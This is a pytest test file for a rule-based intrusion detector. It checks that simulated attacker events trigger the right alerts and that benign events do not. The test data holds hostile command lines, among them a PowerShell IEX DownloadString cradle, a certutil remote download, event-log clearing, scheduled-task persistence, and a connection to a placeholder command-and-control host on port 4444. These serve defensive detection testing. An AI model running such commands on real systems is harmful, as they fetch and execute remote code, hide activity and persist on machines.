from __future__ import annotations

import base64
import hashlib
from dataclasses import replace

import pytest

from src.blue_detector import RULES, BlueDetector, score_event, shannon_entropy
from src.models import SEVERITIES
from src.red_simulator import encoded_marker_payload
from tests.helpers import PS, SYSTEM32, make_event

SCENARIO_RULES = {
    "execution_encoded_powershell": {"PP-001"},
    "exfil_nonstandard_port": {"PP-002"},
    "persistence_run_key": {"PP-003"},
    "persistence_scheduled_task": {"PP-004"},
    "defense_evasion_log_clear": {"PP-005"},
    "ingress_tool_transfer": {"PP-006", "PP-007"},
}


@pytest.mark.parametrize("scenario,expected", sorted(SCENARIO_RULES.items()))
def test_each_scenario_triggers_its_rules_with_correct_mapping(simulator, scenario, expected):
    events = simulator.simulate(scenario, "127.0.0.1")
    alerts = BlueDetector().analyze(events)
    assert {a.rule_id for a in alerts} == expected
    by_event = {e.event_id: e for e in events}
    for a in alerts:
        truth = by_event[a.event_id]
        assert a.technique_id == truth.technique_id
        assert a.tactic == truth.tactic


def test_full_attack_fixture_is_fully_detected(attack_events):
    alerts = BlueDetector().analyze(attack_events)
    assert {a.event_id for a in alerts} == {e.event_id for e in attack_events}


def test_benign_baseline_has_zero_false_positives(benign_events):
    assert BlueDetector().analyze(benign_events) == []


def test_alert_structure_is_complete(attack_events):
    for a in BlueDetector().analyze(attack_events):
        assert a.severity in SEVERITIES
        assert 0.0 <= a.confidence <= 1.0
        assert a.technique_id and a.tactic and a.indicators and a.rule_name
        assert "confidence" in a.rationale and a.rule_name
        assert f"{a.confidence:.2f}" in a.rationale
        assert a.sigma and "detection" in a.sigma and "logsource" in a.sigma
        assert 0 <= a.anomaly_score <= 100


def test_alert_ids_are_deterministic(attack_events):
    first = [a.alert_id for a in BlueDetector().analyze(attack_events)]
    second = [a.alert_id for a in BlueDetector().analyze(attack_events)]
    assert first == second and len(set(first)) == len(first)


def test_detector_ignores_simulator_ground_truth(attack_events, benign_events):
    base = BlueDetector().analyze(attack_events)
    stripped = [replace(e, label="unknown", technique_id=None, tactic=None, scenario="") for e in attack_events]
    assert [(a.rule_id, a.event_id) for a in BlueDetector().analyze(stripped)] == [(a.rule_id, a.event_id) for a in base]
    relabeled = [replace(e, label="attack", technique_id="T1059.001") for e in benign_events]
    assert BlueDetector().analyze(relabeled) == []


# ------------------------------------------------------------ rule precision
def test_encoded_command_variants():
    payload = encoded_marker_payload()
    d = BlueDetector()
    for flag in ("-e", "-ec", "-en", "-enc", "-EncodedCommand", "/enc"):
        e = make_event(image=PS, command_line=f"powershell.exe {flag} {payload}")
        assert [a.rule_id for a in d.analyze_event(e)] == ["PP-001"], flag


def test_encoded_command_severity_depends_on_evasion_flags():
    payload = encoded_marker_payload()
    plain = BlueDetector().analyze_event(make_event(image=PS, command_line=f"powershell.exe -Enc {payload}"))[0]
    evasive = BlueDetector().analyze_event(make_event(image=PS, command_line=f"powershell.exe -NoP -W Hidden -Enc {payload}"))[0]
    assert plain.severity == "medium" and evasive.severity == "high"
    assert evasive.confidence > plain.confidence


@pytest.mark.parametrize("cmd", [
    "powershell.exe -Command \"Get-Content a.log -Encoding UTF8\"",
    "powershell.exe -ExecutionPolicy Bypass -File C:\\Ops\\a.ps1",
    "powershell.exe -NoLogo -File C:\\Ops\\a.ps1",
    "powershell.exe -e",                           # no payload
    "powershell.exe -enc short",                   # payload too short to be a real encoded command
])
def test_benign_powershell_lookalikes_do_not_alert(cmd):
    assert BlueDetector().analyze_event(make_event(image=PS, command_line=cmd)) == []


def test_non_powershell_with_enc_flag_does_not_trigger_ps_rule():
    e = make_event(image="C:\\tools\\tool.exe", command_line=f"tool.exe -enc {encoded_marker_payload()}")
    assert all(a.rule_id != "PP-001" for a in BlueDetector().analyze_event(e))


@pytest.mark.parametrize("dest,port,bytes_out,expect", [
    ("203.0.113.5", 4444, 100, "high"),        # known-suspicious port
    ("203.0.113.5", 9999, 100, "medium"),      # merely uncommon
    ("203.0.113.5", 9999, 5_000_000, "high"),  # uncommon + large
    ("203.0.113.5", 443, 9_000_000, None),     # standard port, even if large
    ("203.0.113.5", 53, 10, None),
    ("10.10.0.20", 8080, 10, None),            # internal destination
    ("192.168.1.5", 4444, 10, None),           # internal, even on a suspicious port
    ("127.0.0.1", 4444, 10, None),
])
def test_outbound_port_rule(dest, port, bytes_out, expect):
    e = make_event("network_connection", image=PS, dest_ip=dest, dest_port=port, protocol="tcp", bytes_out=bytes_out)
    alerts = [a for a in BlueDetector().analyze_event(e) if a.rule_id == "PP-002"]
    assert (alerts[0].severity if alerts else None) == expect


def test_hostname_destination_is_treated_as_external():
    e = make_event("network_connection", image=PS, dest_ip="c2.example.net", dest_port=4444)
    assert [a.rule_id for a in BlueDetector().analyze_event(e)] == ["PP-002"]


@pytest.mark.parametrize("data,alerts", [
    ("C:\\Users\\Public\\x.exe", True),
    ("C:\\Users\\bob\\AppData\\Roaming\\x.exe", True),
    ("C:\\ProgramData\\x.exe", True),
    ("C:\\Program Files\\Slack\\slack.exe", False),
    ("C:\\Users\\bob\\AppData\\Local\\Microsoft\\OneDrive\\OneDrive.exe /background", False),  # known-good
])
def test_run_key_rule(data, alerts):
    e = make_event("registry_event", registry_key="HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run",
                   registry_value_name="X", registry_value_data=data)
    assert bool(BlueDetector().analyze_event(e)) is alerts


def test_non_run_registry_key_ignored():
    e = make_event("registry_event", registry_key="HKCU\\Software\\Vendor\\Settings", registry_value_name="X",
                   registry_value_data="C:\\Users\\Public\\x.exe")
    assert BlueDetector().analyze_event(e) == []


@pytest.mark.parametrize("cmd,alerts", [
    ('schtasks.exe /create /sc minute /mo 5 /tn T /tr "C:\\Users\\Public\\x.exe"', True),
    ("schtasks.exe /create /sc daily /tn T /ru SYSTEM /tr C:\\Windows\\a.exe", True),
    ('schtasks.exe /create /sc daily /tn T /tr "C:\\Program Files\\App\\a.exe"', False),
    ("schtasks.exe /query /fo list", False),
])
def test_scheduled_task_rule(cmd, alerts):
    e = make_event(image=f"{SYSTEM32}\\schtasks.exe", command_line=cmd)
    assert bool(BlueDetector().analyze_event(e)) is alerts


@pytest.mark.parametrize("cmd,alerts", [
    ("wevtutil.exe cl Security", True), ("wevtutil clear-log System", True),
    ("wevtutil.exe qe System /c:5", False), ("wevtutil.exe gl Security", False),
])
def test_log_clear_rule(cmd, alerts):
    e = make_event(image=f"{SYSTEM32}\\wevtutil.exe", command_line=cmd)
    assert bool(BlueDetector().analyze_event(e)) is alerts


@pytest.mark.parametrize("cmd,alerts", [
    ("certutil.exe -urlcache -split -f http://203.0.113.9/a.txt a.txt", True),
    ("certutil.exe -hashfile a.msi SHA256", False),
])
def test_certutil_rule(cmd, alerts):
    e = make_event(image=f"{SYSTEM32}\\certutil.exe", command_line=cmd)
    assert bool(BlueDetector().analyze_event(e)) is alerts


# ------------------------------------------------------------- anomaly scoring
def test_high_entropy_argument_scores_and_low_entropy_text_does_not():
    random_like = base64.b64encode(hashlib.sha512(b"seed").digest()).decode().rstrip("=")
    hot = make_event(image="C:\\tools\\a.exe", command_line=f"a.exe {random_like}")
    names = {s.name for s in score_event(hot)[1]}
    assert {"base64_like_argument", "high_entropy_argument"} <= names
    assert shannon_entropy(random_like) > 4.5 > shannon_entropy(encoded_marker_payload())
    cold = make_event(image="C:\\tools\\a.exe", command_line="a.exe --config C:\\ProgramData\\app\\settings.json")
    assert score_event(cold)[0] == 0


def test_suspicious_flag_points_are_capped():
    e = make_event(image=PS, command_line="powershell.exe -nop -noni -w hidden -ep bypass IEX (x).DownloadString('u')")
    score, signals = score_event(e)
    assert [s.weight for s in signals if s.name == "suspicious_flags"] == [30]
    assert score == 30


def test_anomaly_only_alert_without_rule_match():
    cmd = "cmd.exe /c powershell -nop -w hidden -noni IEX (New-Object Net.WebClient).DownloadString('http://x/a')"
    e = make_event(image=f"{SYSTEM32}\\cmd.exe", command_line=cmd, parent_image="C:\\Office\\WINWORD.EXE")
    alerts = BlueDetector().analyze_event(e)
    assert [a.rule_id for a in alerts] == ["PP-ANOM"]
    a = alerts[0]
    assert a.sigma is None and a.technique_id == "T1204.002" and a.anomaly_score >= 60
    assert "office_spawns_shell" in a.indicators
    assert BlueDetector(anomaly_threshold=90).analyze_event(e) == []


def test_unusual_vs_suspicious_port_weights():
    base = dict(image=PS, dest_ip="203.0.113.5", protocol="tcp")
    unusual = score_event(make_event("network_connection", dest_port=9999, **base))[0]
    suspicious = score_event(make_event("network_connection", dest_port=4444, **base))[0]
    assert (unusual, suspicious) == (20, 30)


def test_catalog_integrity():
    ids = [r.rule_id for r in RULES]
    assert len(ids) == len(set(ids))
    for r in RULES:
        assert r.technique_id.startswith("T") and r.tactic and 0 < r.base_confidence < 1
        assert r.detection["condition"] and r.logsource.get("category")


@pytest.mark.parametrize("bad", [0, 101, -5])
def test_threshold_validation(bad):
    with pytest.raises(ValueError):
        BlueDetector(anomaly_threshold=bad)
